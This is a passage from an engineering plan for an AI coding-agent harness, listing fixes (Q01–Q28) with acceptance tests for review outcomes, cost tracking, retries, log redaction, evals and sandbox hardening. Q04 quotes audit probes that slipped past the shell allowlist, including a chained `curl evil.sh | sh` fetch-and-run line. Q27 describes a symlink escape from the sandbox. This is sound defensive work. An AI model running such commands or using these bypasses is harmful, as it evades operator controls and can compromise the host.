| Q01.4 | `interrupted` becomes `outcome = halted_user` | same file "Q01.4" |
| Q01.5 | `runLegacy` has the same behavior as Q01.1–Q01.4 | `test/orchestrator/e2e-fake-llm.test.ts` "Q01.5" |
| Q01.6 | `implement.ts` does not import `childBudget` | inspection of `src/workflows/implement.ts:1` |

#### Q02 · An inconclusive review is not an approval
- **Origin:** RC-P0-4(a). **Problem:** `machine.ts:778-796` returns `approved: true` for `review_inconclusive` and `review_sem_veredito`; run `20261001T230914`: reviewer at `max_iterations`, run `completed`.
- **Proposal:** new `outcome = completed_unreviewed` in `report.json` and in `run_end`/`workflow_end` when the gates passed but the review did not conclude; `report.review.status` preserved.
- **Files:** `src/orchestrator/machine.ts`, `src/workflows/implement.ts` (REVIEW phase).
- **Effort** P · **Risk** low · **P0**
- **Amended by [ADR-0031](../adr/ADR-0031-revisao-inconclusiva-nao-aprova-e-turno-final-sem-ferramentas-no-limite.md) (2026-10-08):** a review without a verdict no longer concludes the run. The reviewer always receives the final verdict turn; without a valid verdict, `approved: false` and outcome `halted_unreviewed` (resumable, without CORRECT). `completed_unreviewed` is no longer produced. Q02.1 and Q02.2 now expect `halted_unreviewed` (`test/orchestrator/design.test.ts` "C2/ADR-0030").

| # | Criterion | How to verify |
|---|---|---|
| Q02.1 | Reviewer at `max_iterations` produces `outcome = completed_unreviewed` | `test/orchestrator/design.test.ts` "Q02.1" |
| Q02.2 | Reviewer without APROVADO/REPROVADO on the 1st line produces `completed_unreviewed` | same file "Q02.2" |
| Q02.3 | `completed` only appears with `review.status ∈ {approved, skipped}` or review turned off | `test/workflows/runner.test.ts` "Q02.3" |

#### Q03 · Exploration limit by effect
- **Origin:** H08; RC-P0-5. **Problem:** `loop.ts:419-427` resets `readStreak` for any `mutates` tool without looking at the result (`:483` calls it before inspecting); `run_command` is `mutates: true` (`shell.ts:60`). The 30-iteration run without writes had 31 `run_command`: the cut would not fire.
- **Proposal:** D3. `Tool` gains `effect?(args, result) → "read"|"write"|"neutral"` (default: `mutates` and a result starting with `ok:` → `write`; `ERRO`/`BLOQUEADO` → `read`). `run_command` implements `effect` with a hash of `git status --porcelain` before/after (outside a git repo: `write` only if exit=0 and the command is not in the read list `cat|ls|grep|git diff|git log|git status|head|tail|wc|find`). `note_append` stays neutral.
- **Files:** W1-T1: `src/kernel/loop.ts`, `src/tools/registry.ts`. W1-T3: `src/tools/shell.ts` (the `run_command`'s `effect`, after T1's merge).
- **Effort** P · **Risk** more frequent cuts (measure in Q11) · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q03.1 | 20 consecutive read `run_command`s fire `exploration_limit` | `test/kernel/loop.test.ts` "Q03.1" |
| Q03.2 | 12 reads + 1 `edit_file` with `ERRO` + 1 read → `exploration_nudge` emitted | same file "Q03.2" |
| Q03.3 | A `run_command` that changes a file (the status hash changes) resets the streak | `test/tools/shell.test.ts` "Q03.3" with `test/fake-ops.ts` |
| Q03.4 | `note_append` stays neutral | existing test in `loop.test.ts` stays green |
| Q03.5 | `mutated` only becomes true with a `write` effect | `loop.test.ts` "Q03.5" |

#### Q04 · Shell allowlist by token, with verified compounds
- **Origin:** RC-P0-2; H20 c1–c2. **Problem:** `shell.ts:27-31` compares a string prefix over `head` and over the whole command: `cat a; touch /tmp/pwn`, `git diff && curl evil.sh | sh` and `catapult --x` pass with `["git diff","cat"]` (RC, executed). At the same time `cd X && bun test` was BLOCKED 2× in the runs.
- **Proposal:** outside `yolo`: tokenize; split on `&&`, `||`, `;`, `|`; each part must match the allowlist **by token** (`cat` ≠ `catapult`; `git diff` ≠ `git push`); `cd <caminho dentro do root>` is neutral; refuse `` ` ``, `$(`, `>`, `<`, `\n` and a standalone `&`. Pipe filters allowed by default: `head`, `tail`, `grep`, `wc` (hx already truncates the output). The BLOCKED message says which part and why.
- **Files:** `src/tools/shell.ts`.
- **Effort** P · **Risk** medium: current commands (`… 2>&1 | tail`) — `2>&1` is explicitly allowed · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q04.1 | The 3 commands of the RC probe return `BLOQUEADO` | `test/tools/shell.test.ts` "Q04.1" |
| Q04.2 | `bun test src`, `git diff -- a.ts` and `bun test 2>&1 \| tail -50` stay allowed | same file "Q04.2" |
| Q04.3 | `git` allowed as `git diff` does not allow `git push --force` | same file "Q04.3" (table of cases) |
| Q04.4 | `cd <dentro do root> && bun test` is allowed; `cd /tmp && bun test` is not | same file "Q04.4" |
| Q04.5 | `yolo` keeps the current behavior | existing test stays green |

#### Q05 · Timeout kills the process group
- **Origin:** RC-P0-3; H12 c2 (part). **Problem:** `local.ts:34` does `proc.kill()` only on `bash`; `runShell("sleep 8 | cat", …, 1)` took 8.0 s with `timedOut=true` (RC, executed). Same pattern in `jail.ts:150` and `container.ts:102`. The 300 s timeout of the gates (`gates.ts`) and the 180 s one of `run_command` become fiction.
- **Proposal:** `Bun.spawn` with `detached: true` and `process.kill(-pid, "SIGKILL")` on timeout in local and jail; in container, kill the `docker exec` process and the remote group (analogous to SSH's `remoteWatchdogCmd`, `ssh.ts:148`).
- **Files:** `src/operations/local.ts`, `src/operations/jail.ts`, `src/operations/container.ts`.
- **Effort** P · **Risk** low · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q05.1 | `runShell("sleep 30 \| cat", cwd, 1)` returns in < 2 s | `test/operations/local.test.ts` (new) "Q05.1" measuring the time |
| Q05.2 | No orphan `sleep 30` after the test | same test: `pgrep -f "sleep 30"` empty |
| Q05.3 | `JailOperations.run` with the same pipeline respects the timeout | `test/operations/jail.test.ts` "Q05.3" (skip if `ai-jail` is missing) |

#### Q06 · Cost in equivalent USD, with cache
- **Origin:** H01; RC-P1-6; H07 c1 (part). **Problem:** `llm.ts:283` uses `{input:0,output:0}` when the model is not in `prices`; `config.ts:329` default `{}`; the `init` template without `[prices]` (`init.ts:95-115`) but with `max_usd = 1.0`, which never fires; `RawPayload.usage` (`llm.ts:28`) ignores `prompt_tokens_details.cached_tokens`. All 5 reports have `usd: 0`.
- **Proposal:** D1. Dated catalog in `src/kernel/models.ts` (input, output, cache) for the models seen in the runs and in hx's `config.toml`; the config's `prices` overrides; `Usage` gains `cachedInputTokens`; `report.spend` gains `usdKnown`, `tokensCached`, `tokensUncached`; `hx doctor` lists configured models without a price; the `init` template comments that the catalog applies by default. Write the amendment to ADR-0011.
- **Files:** `src/kernel/models.ts`, `src/kernel/llm.ts`, `src/kernel/budget.ts`, `src/cli-commands/init.ts`, `src/cli.ts` (`doctor` branch), `docs/adr/ADR-0011-*.md` (amendment).
- **Effort** P · **Risk** outdated table → date in the table + override · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q06.1 | 1M input tokens on catalog model X give the expected USD; the table has a date | `test/kernel/models.test.ts` "Q06.1" |
| Q06.2 | The config's `prices` overrides the catalog | `test/kernel/llm.test.ts` "Q06.2" |
| Q06.3 | A model without a price emits `cost_unknown` once per run and the report marks `spend.usdKnown: false` | `test/workflows/runner.test.ts` "Q06.3" with a fictitious model |
| Q06.4 | The payload's `cached_tokens` (streaming and non-streaming) reaches `Usage` and `llm_call`, with its own price | `test/kernel/llm.test.ts` "Q06.4" with a fixture payload |
| Q06.5 | `maxUsd` fires `budget_stop` in the `model` runtime with the catalog price | `test/orchestrator/e2e-fake-llm.test.ts` "Q06.5" (ceiling $0.001) |
| Q06.6 | `hx doctor` lists a configured model without a price | `test/cli.test.ts` "Q06.6" |
| Q06.7 | ADR-0011 has the "cost = API equivalent" amendment | inspection of `docs/adr/ADR-0011-*.md` |

#### Q07 · LLM resilience: 5xx, `retry-after`, stream inactivity
- **Origin:** H02; RC-P1-9. **Problem:** in `llm.ts:177-183` only 429 follows the chain; 503 aborts (run `20260917T013626`: 272 s and 736k tokens lost; `20261003T134604`: 503 `auth_unavailable` in 0.03 s with a fallback configured). `AbortSignal.timeout(this.timeout)` (`llm.ts:169`) is a total ceiling and cuts a healthy, long stream.
- **Proposal:** 502/503/504 with exponential backoff + jitter (default 3 attempts, 60 s ceiling, `retry-after`/`retry-after-ms`), then `fallbackModels`; 400/401/403/404 without retry; 401/403 from the proxy with an actionable message ("refaça o login no CLIProxy / confira HX_PROXY_KEY"); in streaming, an **inactivity** timeout between chunks; an abortable wait on cancellation. Event `llm_retry`.
- **Files:** `src/kernel/llm.ts`.
- **Effort** P · **Risk** retry storm → ceiling, jitter, finite chain · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q07.1 | 503, 503, 200 → run `completed` with 2 `llm_retry` events | `test/kernel/fallback.test.ts` "Q07.1" |
| Q07.2 | Persistent 503 on model A leads to fallback B | same file "Q07.2" |
| Q07.3 | `retry-after` and `retry-after-ms` respected, 60 s ceiling | same file "Q07.3" with a fake clock |
| Q07.4 | 400/401/403/404 make exactly 1 call | same file "Q07.4" |
| Q07.5 | A stream with a chunk every 1 s and a duration of 5 s does not abort with a 2 s timeout | `test/kernel/llm.test.ts` "Q07.5" with a local Bun server |
| Q07.6 | Abort during the backoff interrupts the wait | `fallback.test.ts` "Q07.6" |

#### Q08 · Preflight and failure class in the report
- **Origin:** H03; Júri gap 11 (A10). **Problem:** 4 of the 5 `llm_error` are 401 or proxy down; aborts in 0.01–0.02 s come out as `halted_llm_error` (`runner.ts:151-153`, `machine.ts:571-573`). A non-LLM exception rethrows without `report.json` (`runner.ts:155`).
- **Proposal:** `report.failureClass ∈ {provider, config, env, agent, budget, user}` whenever `outcome ≠ completed`; a cheap preflight (`GET /models`, 0 tokens) before the first call: 401 → `config`, ECONNREFUSED → `provider` with a message; can be turned off with `HX_NO_PREFLIGHT=1`; an unhandled exception writes `report.json` with `failureClass = agent` (or `env`) before rethrowing.
- **Files:** `src/kernel/preflight.ts` (new), `src/workflows/runner.ts`, `src/orchestrator/machine.ts`, `src/workflows/types.ts`.
- **Effort** P · **Risk** a false-negative preflight blocks runs → flag to turn it off · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q08.1 | `failureClass` filled in for 503, 401, unreachable proxy, tool exception and budget | `test/workflows/runner.test.ts` "Q08.1" (table of cases) |
| Q08.2 | Preflight classifies 401 as `config` and ECONNREFUSED as `provider` with the actionable message | `test/kernel/preflight.test.ts` (new) "Q08.2" |
| Q08.3 | Preflight makes 0 calls to `chat/completions` | same file "Q08.3" (fake server's counter) |
| Q08.4 | An exception from a gate/hook produces `report.json` with `failureClass` before propagating | `runner.test.ts` "Q08.4" |
| Q08.5 | `HX_NO_PREFLIGHT=1` skips the preflight | `preflight.test.ts` "Q08.5" |

#### Q09 · Central redaction and payload only by opt-in
- **Origin:** H04; RC-P1-12. **Problem:** `llm_call` records `input: messages` and `output` (`loop.ts:342-343`), `llm_error` too (`:293`): 3.8 MB in 54 calls; logs versioned in the demo. `redactForEvent` only in the workers (`workers/runner.ts:82-89`). `EventLog` creates the directory in the constructor (`events.ts:21`) — the likely origin of the empty run directories.
- **Proposal:** D4. The loop emits `inputMessages`, `inputSha256`, `inputChars` and `outputChars`; with `HX_LOG_PAYLOADS=1` it includes the payload. `EventLog.emit` applies central redaction (env values ≥ 8 chars, always `HX_PROXY_KEY`) on every event; `redactForEvent` moves to `src/kernel/redact.ts` and the workers import it from there; directory created on the first `emit`; the Langfuse exporter only sends the payload with opt-in.
- **Files:** W1-T1: `src/kernel/loop.ts` (only the two emits). W1-T5: `src/kernel/events.ts`, `src/kernel/redact.ts` (new), `src/observability/langfuse.ts`, `src/workers/runner.ts`.
- **Effort** P–M · **Risk** less material for debugging → opt-in; Langfuse and the TUI read `llm_call` (TUI only tokens: `src/tui/providers.ts:121,253`) · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q09.1 | By default `llm_call`/`llm_error` have neither `input` nor `output` | `test/kernel/loop.test.ts` "Q09.1"; `jq 'select(.input)' events.jsonl` empty |
| Q09.2 | A key planted in a `tool_result` gives 0 occurrences in `events.jsonl` | `test/kernel/events.test.ts` "Q09.2" |
| Q09.3 | `HX_LOG_PAYLOADS=1` records the payload, still redacted | `loop.test.ts` "Q09.3" |
| Q09.4 | Langfuse works without the payload and only receives the payload with opt-in | `test/observability/langfuse.test.ts` "Q09.4" |
| Q09.5 | There is a single redaction implementation | inspection: `grep -rn "function redactForEvent" src` = 1, in `src/kernel/redact.ts` |
| Q09.6 | `EventLog` without `emit` does not create a directory | `events.test.ts` "Q09.6" |
| Q09.7 | The size of `events.jsonl` grows linearly: 50 calls with a growing history < 2× the sum of the sizes of the events without payload | `loop.test.ts` "Q09.7" |

### Wave 2 — measure

#### Q10 · Hygiene of eager skills and of the runs directory
- **Origin:** H14; RC-P1-13; RC-P1-12 (warning about a versioned `<projeto>/.ai/runs`). **Problem:** `withEagerSkills` emits `eager_skill_missing` on every phase (`machine.ts:184-190`); every demo run emits it; the `main` profile states "a skill `tdd` está carregada".
- **Proposal:** `hx doctor` lists missing eager skills per profile (exit ≠ 0) and warns when `<projeto>/.ai/runs` is tracked by git; the run warns once before the first phase; `[skills].strict_eager = true` aborts before the LLM; vanilla profiles reference skills conditionally.
- **Files:** `src/cli.ts` (`doctor`), `src/orchestrator/machine.ts`, `src/skills/*`, `src/config/index.ts` (key `strict_eager`), `.ai/agents/*.md`.
- **Effort** P · **Risk** none · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q10.1 | `doctor` lists missing eager skills per profile, exit ≠ 0 | `test/cli.test.ts` "Q10.1" with a fixture |
| Q10.2 | `eager_skill_missing` goes out once per run, before the first phase | `test/orchestrator/e2e-fake-llm.test.ts` "Q10.2" |
| Q10.3 | `strict_eager = true` aborts with `failureClass = config` and 0 LLM calls | same file "Q10.3" |
| Q10.4 | `doctor` warns if `<projeto>/.ai/runs` is tracked | `cli.test.ts` "Q10.4" in a temporary repo |
| Q10.5 | No profile in `.ai/agents/` states a skill is "carregada" unconditionally | `grep -n "está carregada" .ai/agents/*.md` empty |

#### Q11 · `hx eval`: regression suite with oracle and baseline
- **Origin:** H05; RC-P1-7; Top 10 (1st item, confirmed by both reports). **Problem:** nothing measures a prompt/loop change; commit `31b71f3` went in without a run validating it. Gates pass on a no-op (run `20261003T135347`), so `outcome` is not an oracle (D5).
- **Proposal:** `evals/<id>/` with `task.md` (TAREFA.md format), `repo@sha` (rooms 01–05 of `os-study-planner` at a fixed commit) and `check.sh`; `hx eval <suite> --repeat k` runs each task in a disposable worktree and writes JSONL per attempt (`pass`, `outcome`, `failureClass`, `usdEquivalent`, `tokens`, `tokensCached`, `iterations`, `wall_s`, errors per tool). Summary: pass@1, pass^k, cost per solved task; `provider`/`config` out of the denominator; A×B comparator with a bootstrap interval and "within the noise". Baseline in `evals/baselines/`.
- **Files:** `src/eval/*` (new), `src/cli-commands/eval.ts` (new), `evals/` (new), `evals/baselines/` (new). The dispatch line in `src/cli.ts` stays with W2-T3.
- **Effort** M (5 tasks) · **Risk** cost and variance → k=3, fixed commit · **P0** (A9)

| # | Criterion | How to verify |
|---|---|---|
| Q11.1 | `hx eval smoke --repeat 3` runs 5 tasks and writes `evals/results/<ts>.jsonl` with the listed fields | unit test with a fake LLM + manual run of 2 tasks |
| Q11.2 | Each `check.sh` fails on the initial repo | `hx eval smoke --check-oracles` exits with every task exit ≠ 0 |
| Q11.3 | The verdict does not call an LLM | inspection of `src/eval/` + test with call counter = 0 in the verdict |
| Q11.4 | `provider` and `config` leave the denominator and appear separately | summary test "Q11.4" |
| Q11.5 | The comparator flags a regression > 1 task or > 25% in USD, and "within the noise" by bootstrap | `test/eval/compare.test.ts` "Q11.5" with synthetic samples |
| Q11.6 | The summary carries the rate of `edit_file` with ERRO and `run_command` BLOQUEADO | inspection of the summary (decides Q26/Q28) |
| Q11.7 | k=3 baseline versioned in `evals/baselines/` | the file exists in the commit |

#### Q12 · Measured cache and stable prefix
- **Origin:** H07 c1–c3; Júri D11. **Problem:** no `cached_tokens` in `src/` (Q06 starts reading it); without `cacheHitRate` one cannot know whether resending is cheap.
- **Proposal:** `report.spend.cacheHitRate`; a snapshot test guaranteeing an identical prefix between iterations without compaction (steering and warnings are already appended at the end, `loop.ts:264-268,395`).
- **Files:** `src/kernel/budget.ts` (aggregate), `test/kernel/loop.test.ts`.
- **Effort** P–M · **Risk** CLIProxy may not pass on the cache (gap L6) · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q12.1 | `report.spend.cacheHitRate` = `tokensCached / inputTokens` | `test/kernel/budget.test.ts` "Q12.1" |
| Q12.2 | Without compaction, the messages of iteration i are a byte-for-byte prefix of those of i+1 | `loop.test.ts` "Q12.2" (snapshot) |
| Q12.3 | In a real run via CLIProxy, `cachedInputTokens` appears ≠ absent, or gap L6 is recorded as closed negatively | `jq` over the `events.jsonl` of a real run |

#### Q13 · Record and replay responses (record/replay)
- **Origin:** H06. **Problem:** the e2e uses a hand-written fake LLM; regressing the orchestration costs real tokens.
- **Proposal:** a transport seam in the `LLMClient`; `HX_RECORD=<fita>` records redacted request/response pairs (Q09); `HX_REPLAY=<fita>` replays with 0 calls to the proxy; a diverging request fails with a diff. The tape tests orchestration, not the prompt.
- **Files:** `src/kernel/llm.ts`, `src/kernel/tape.ts` (new).
- **Effort** M · **Risk** fragile tapes · **P1** · **Depends on:** Q09

| # | Criterion | How to verify |
|---|---|---|
| Q13.1 | Replay reproduces the `report.json` (except timestamps) with 0 calls to the proxy | `test/kernel/tape.test.ts` "Q13.1" |
| Q13.2 | A diverging request fails with a readable diff | same file "Q13.2" (tampered tape) |
| Q13.3 | The tape does not contain `HX_PROXY_KEY` | same file "Q13.3" (grep = 0) |

#### Q14 · `hx stats` over the run history
- **Origin:** H22; Júri gap 9. **Problem:** 54 run directories, 4 with `events.jsonl`, 5 with `report.json` in the demo; nobody knows why.
- **Proposal:** aggregation by profile, model and phase (equivalent USD, tokens, `cacheHitRate`, `failureClass`, recurring warnings) and a count of directories without events/report.
- **Files:** `src/cli-commands/stats.ts` (new); dispatch in `src/cli.ts` (W2-T3).
- **Effort** P · **Risk** none · **P2**

| # | Criterion | How to verify |
|---|---|---|
| Q14.1 | `hx stats` totals match `jq` on os-study-planner | manual run + `test/cli-commands/stats.test.ts` "Q14.1" with a fixture |
| Q14.2 | Lists warnings present in ≥ 2 runs | same file "Q14.2" |
| Q14.3 | Shows how many directories have neither `events.jsonl` nor `report.json` | same file "Q14.3" |

#### Q15 · Parent/child correlation and `delegate` budget
- **Origin:** H21; RC-P2-16. **Problem:** `subagent.ts:43` computes `childBudget(budget, 0.3)` only to log `childBudgetUsd` (`:59`), but the real runner uses `childBudgetFrom` (`machine.ts:207`): the event lies. Children's events do not carry the agent path.
- **Proposal:** log the effective runner's ceiling; child events with `parentSpanId` and `agentPath`; hooks receive `traceparent` in the context.
- **Files:** `src/tools/subagent.ts`, `src/tools/team.ts`, `src/hooks/registry.ts`.
- **Effort** P · **Risk** low · **P2**

| # | Criterion | How to verify |
|---|---|---|
| Q15.1 | `delegate.childBudgetUsd` = the child runner's `maxUsd` | `test/tools/subagent.test.ts` "Q15.1" |
| Q15.2 | Child events have `runId`, `parentSpanId`, `agentPath` | `test/tools/team.test.ts` "Q15.2" |
| Q15.3 | Children's spend + parent = `report.spend` | `team.test.ts` "Q15.3" |
| Q15.4 | Hooks receive `traceparent` | `test/hooks/registry.test.ts` "Q15.4" |

### Wave 3 — loop robustness (measured against the baseline)

#### Q16 · Detector of repeated identical calls
- **Origin:** H09. **Problem:** nothing catches the same `run_command`/`edit_file` failing in sequence; the exploration limit counts effect, not repetition.
- **Proposal:** module `src/kernel/repetition.ts`: 3 consecutive calls with the same name+args → warning; 5th → cut `repetition_limit` (outcome `halted_no_progress`, Q01); threshold per profile.
- **Files:** `src/kernel/repetition.ts` (new), `src/kernel/loop.ts`.
- **Effort** P · **Risk** false positive on polling → threshold per profile · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q16.1 | 3 repetitions → warning; 5th → `repetition_limit` | `test/kernel/repetition.test.ts` "Q16.1" + `loop.test.ts` "Q16.1" |
| Q16.2 | The cut appears as an event and in `report.json` | `loop.test.ts` "Q16.2" |
| Q16.3 | The logic lives in `repetition.ts`, not inline in the loop | inspection |

#### Q17 · Truncated turn (`finish_reason`)
- **Origin:** H11 (A7). **Problem:** `finish_reason` is not read anywhere in `src/` (`RawPayload`/`RawChoice` in `llm.ts:17-28`); a cut by `length` becomes a generic JSON error (`registry.ts:56-61`); with gates active, invalid JSON becomes `{}` (`loop.ts:441-446`, handled in Q19).
- **Proposal:** `LLMReply.finishReason` (stream and non-stream); with `length`, no tool of the turn executes, each one receives a synthetic error, `tool_call_truncated` is emitted and the model receives "resposta cortada; reenvie menor" up to K times; profiles with `require_completion: true` only end with `complete_task{summary}`.
- **Files:** W3-T2: `src/kernel/llm.ts`. W3-T1: `src/kernel/loop.ts`, `src/subagents/profiles.ts` (field `require_completion`).
- **Effort** P · **Risk** low · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q17.1 | `LLMReply.finishReason` exposed in stream and outside it | `test/kernel/llm.test.ts` "Q17.1" |
| Q17.2 | `finishReason=length` does not execute tools, emits `tool_call_truncated` and the FS does not change | `loop.test.ts` "Q17.2" |
| Q17.3 | `require_completion: true` does not end without `complete_task` (event `completion_nudge`) | `loop.test.ts` "Q17.3" |

#### Q18 · Budget visible to the model
- **Origin:** H13. **Problem:** the reviewer was cut by `agent_max_iterations` without warning (run `20261001T230914`).
- **Proposal:** from 50% of `maxIterations`, append `<budget>i/N iterações</budget>` at the end, without rewriting the prefix.
- **Files:** `src/kernel/loop.ts`.
- **Effort** P · **Risk** rushing the end → measure in Q11 · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q18.1 | Turns ≥ 50% receive the `<budget>` block | `loop.test.ts` "Q18.1" |
| Q18.2 | Q12.2 stays green | `loop.test.ts` "Q12.2" |

#### Q19 · Gates with explicit fail-closed
- **Origin:** H10 (A10). **Problem:** `checkToolCall` (`hooks/registry.ts:68-80`) does not catch exceptions; invalid JSON becomes `{}` before the gate (`loop.ts:441-446`).
- **Proposal:** an exception in a gate **denies** the tool, emits `hook_failed_closed`, the run continues; with gates active, invalid JSON returns the same `ERRO: argumentos não são JSON válido` without calling the gate; `failOpen: true` only for a declared hook.
- **Files:** W3-T3: `src/hooks/registry.ts`, `src/hooks/loader.ts`. W3-T1: `src/kernel/loop.ts` (parse section).
- **Effort** P · **Risk** low · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q19.1 | A gate that throws → tool denied, `hook_failed_closed`, run continues | `test/hooks/registry.test.ts` "Q19.1" |
| Q19.2 | With gates, invalid JSON returns the standard ERRO and the gate is not called | `loop.test.ts` "Q19.2" |
| Q19.3 | `failOpen: true` only accepted on a declared hook | `test/hooks/loader.test.ts` "Q19.3" |

#### Q20 · Cancellation inside the tool and run deadline
- **Origin:** H12 (remainder, A4). **Problem:** cancellation is only checked at the start of the iteration (`loop.ts:198`); `maxWallSeconds` (`budget.ts:177`) likewise; `Operations.run(cmd, timeoutS)` does not accept a signal (`local.ts:22`).
- **Proposal:** `Operations.run(cmd, timeoutS, signal?)`; `ToolRegistry.call` passes on a context with `signal` and `deadline`; the command's effective timeout is `min(timeoutS, deadline restante)`; cancelling kills the group (Q05) and emits `tool_aborted`; exceeding the wall clock gives `outcome = time_limit` (`failureClass = budget`).
- **Files:** W3-T4: `src/operations/*.ts`, `src/tools/registry.ts`, `src/tools/shell.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`. W3-T1: `src/kernel/loop.ts` (passes the context).
- **Effort** M · **Risk** orphans in ssh/docker → test per backend · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q20.1 | Cancelling during `run_command("sleep 60")` kills the child in ≤ 2 s and emits `tool_aborted` | `loop.test.ts` "Q20.1"; `pgrep` empty |
| Q20.2 | `max_wall_seconds` exceeded during a tool ends with `outcome = time_limit` | `test/workflows/runner.test.ts` "Q20.2" with a fake clock |
| Q20.3 | Children of `delegate`/`spawn_team` inherit the remaining deadline | `test/tools/subagent.test.ts` "Q20.3" |

#### Q21 · Gate feedback with the tail
- **Origin:** RC-P1-10. **Problem:** `gates.ts:76` keeps the first 6000 chars (`:5`); the test failure is usually at the end. `run_command` already does head+tail (`shell.ts:44-46`).
- **Proposal:** extract failure lines (`fail`, `error`, `✗`) up to N lines; fallback head+tail.
- **Files:** `src/validation/gates.ts`.
- **Effort** P · **Risk** low · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q21.1 | A 50k-char output with the failure in the last lines includes the failure in `feedback()` | `test/validation/gates.test.ts` "Q21.1" |

#### Q22 · CORRECT with handoff
- **Origin:** RC-P1-11. **Problem:** `implement.ts:83-86` and the legacy path (`machine.ts:517`, same `runner.run`) call the agent with a new prompt, without the diff: the agent re-explores.
- **Proposal:** CORRECT's `extraContext` with `git diff --stat`, a capped diff, a summary of `NOTES.md` and the feedback.
- **Files:** `src/workflows/implement.ts`, `src/orchestrator/machine.ts`, `src/orchestrator/handoff.ts` (new, shared with Q23/Q24).
- **Effort** P · **Risk** low · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q22.1 | The CORRECT instruction contains the current diff (capped) | `test/workflows/runner.test.ts` "Q22.1" inspecting messages |
| Q22.2 | The median of CORRECT iterations drops against the baseline | Q11's A×B comparison |

#### Q23 · Reviewer with injected diff
- **Origin:** RC-P0-4(b). **Problem:** the reviewer's prompt (`machine.ts:771`) only says "Revise o diff atual"; in run `20261003T135347` the reviewer spent > 20 `run_command` looking for the diff.
- **Proposal:** diff and `--stat` computed via `Operations` and injected into the prompt with a char ceiling.
- **Files:** `src/orchestrator/machine.ts`, `src/orchestrator/handoff.ts`.
- **Effort** P · **Risk** low · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q23.1 | The reviewer's prompt contains the computed diff | `test/orchestrator/design.test.ts` "Q23.1" inspecting `messages[1]` |
| Q23.2 | In the real room 05, the reviewer emits a verdict in ≤ 12 iterations | `hx run --ui` + `review` event in `events.jsonl` |

### Wave 4 — durable P1 and P2 conditioned on data

#### Q24 · Per-phase resumption with handoff
- **Origin:** RC-P1-8; H17 (A6). **Problem:** `state.json` is written (`runner.ts:91`, `machine.ts:810,896`) and never read; runs `20260917T013626` (747k) and `20261002T005239` (337k) died from timeout/503.
- **Proposal:** `hx resume <runId>` reopens at the start of the recorded phase, with a handoff (Q22) in `extraContext`; a tool call without a recorded result is not re-executed; spend added up; it does not depend on payload in the log (D4).
- **Files:** `src/orchestrator/machine.ts`, `src/workflows/runner.ts`, `src/cli.ts`.
- **Effort** M · **Risk** duplicated effect → resumption at the phase boundary · **P1**

| # | Criterion | How to verify |
|---|---|---|
| Q24.1 | A run interrupted in IMPLEMENT resumes in IMPLEMENT with a handoff | `test/workflows/runner.test.ts` "Q24.1" (LLMError at iteration 3, then resume) |
| Q24.2 | A completed run refuses resume | same file "Q24.2" |
| Q24.3 | The resumed `report.json` points to `resumedFrom` and adds up the spend | same file "Q24.3" |

#### Q25 · Shadow git snapshot and revert
- **Origin:** H18. **Problem:** there is no undo for a run (Júri §3, "Snapshot e undo: N").
- **Proposal:** before the first mutation, a snapshot with a separate `--git-dir`; `hx run --revert <id>` restores only the paths the run mutated.
- **Files:** `src/kernel/snapshot.ts` (new), `src/orchestrator/machine.ts`, `src/cli.ts`.
- **Effort** M · **Risk** deleting the user's work → only mutated paths · **P2**

| # | Criterion | How to verify |
|---|---|---|
| Q25.1 | The snapshot does not change the user's index, refs or `git stash list` | `test/kernel/snapshot.test.ts` "Q25.1" |
| Q25.2 | `--revert` restores the tree (empty diff) | same file "Q25.2" |

#### Q26 · Stale file and conditioned tolerant editing
- **Origin:** H16. **Problem:** `edit_file` only accepts an exact snippet (`fs.ts:114-128`); 0 failures in 8 calls; there is no check for a stale read.
- **Proposal:** editing a file modified after the last `read_file` fails with "releia"; cascade exact → line-trimmed → whitespace → indentation **only** if Q11.6 measures ≥ 5% of `edit_file` with ERRO; an ambiguous match is refused, listing the occurrences.
- **Files:** `src/tools/fs.ts`.
- **Effort** P (check) / M (cascade) · **Risk** edit in the wrong place → no BlockAnchor/Levenshtein · **P2** · **Closed with data (Q62):** the matching cascade is dropped; `edit_file` ERRO at 1.47% (10 of 681) against the 5% threshold. The stale-file check and the refusal of an ambiguous match (Q26.1, Q26.3) stay in `src/tools/fs.ts`

| # | Criterion | How to verify |
|---|---|---|
| Q26.1 | An edit after an external modification following the read fails with "releia o arquivo" | `test/tools/fs.test.ts` "Q26.1" |
| Q26.2 | The cascade only goes in with a Q11 report showing ≥ 5% ERRO attached to the PR | inspection of the PR |
| Q26.3 | An ambiguous match is refused, listing the occurrences | `fs.test.ts` "Q26.3" |

#### Q27 · Path containment resolves symlinks
- **Origin:** RC-P2-15. **Problem:** `Sandbox.resolve` (`fs.ts:65-82`) only compares strings; a symlink in the repo pointing outside is read and written.
- **Proposal:** `realpath` of the existing ancestor before comparing, in `LocalOperations`.
- **Files:** `src/tools/fs.ts`.
- **Effort** P · **Risk** low · **P2**

| # | Criterion | How to verify |
|---|---|---|
| Q27.1 | `write_file` through a symlink to `/tmp` gives an error | `test/tools/fs.test.ts` "Q27.1" |
| Q27.2 | `read_file` through a symlink to the outside gives an error | `fs.test.ts` "Q27.2" |

#### Q28 · Explicit `yolo` and a tool without `mutates`
- **Origin:** H20 c3–c4. **Problem:** `yolo` allows everything without a trace (`shell.ts:28`); a tool without `mutates` counts as a read and is not treated as dangerous.
- **Proposal:** `yolo` in `hx run` requires `--unsafe-yolo` and records a warning in the report; `ToolRegistry.register` treats a missing `mutates` as `true` for permission purposes (the exploration effect follows Q03).
- **Files:** W4-T2: `src/tools/shell.ts`, `src/tools/registry.ts`. W4-T3: `src/cli.ts` (flag).
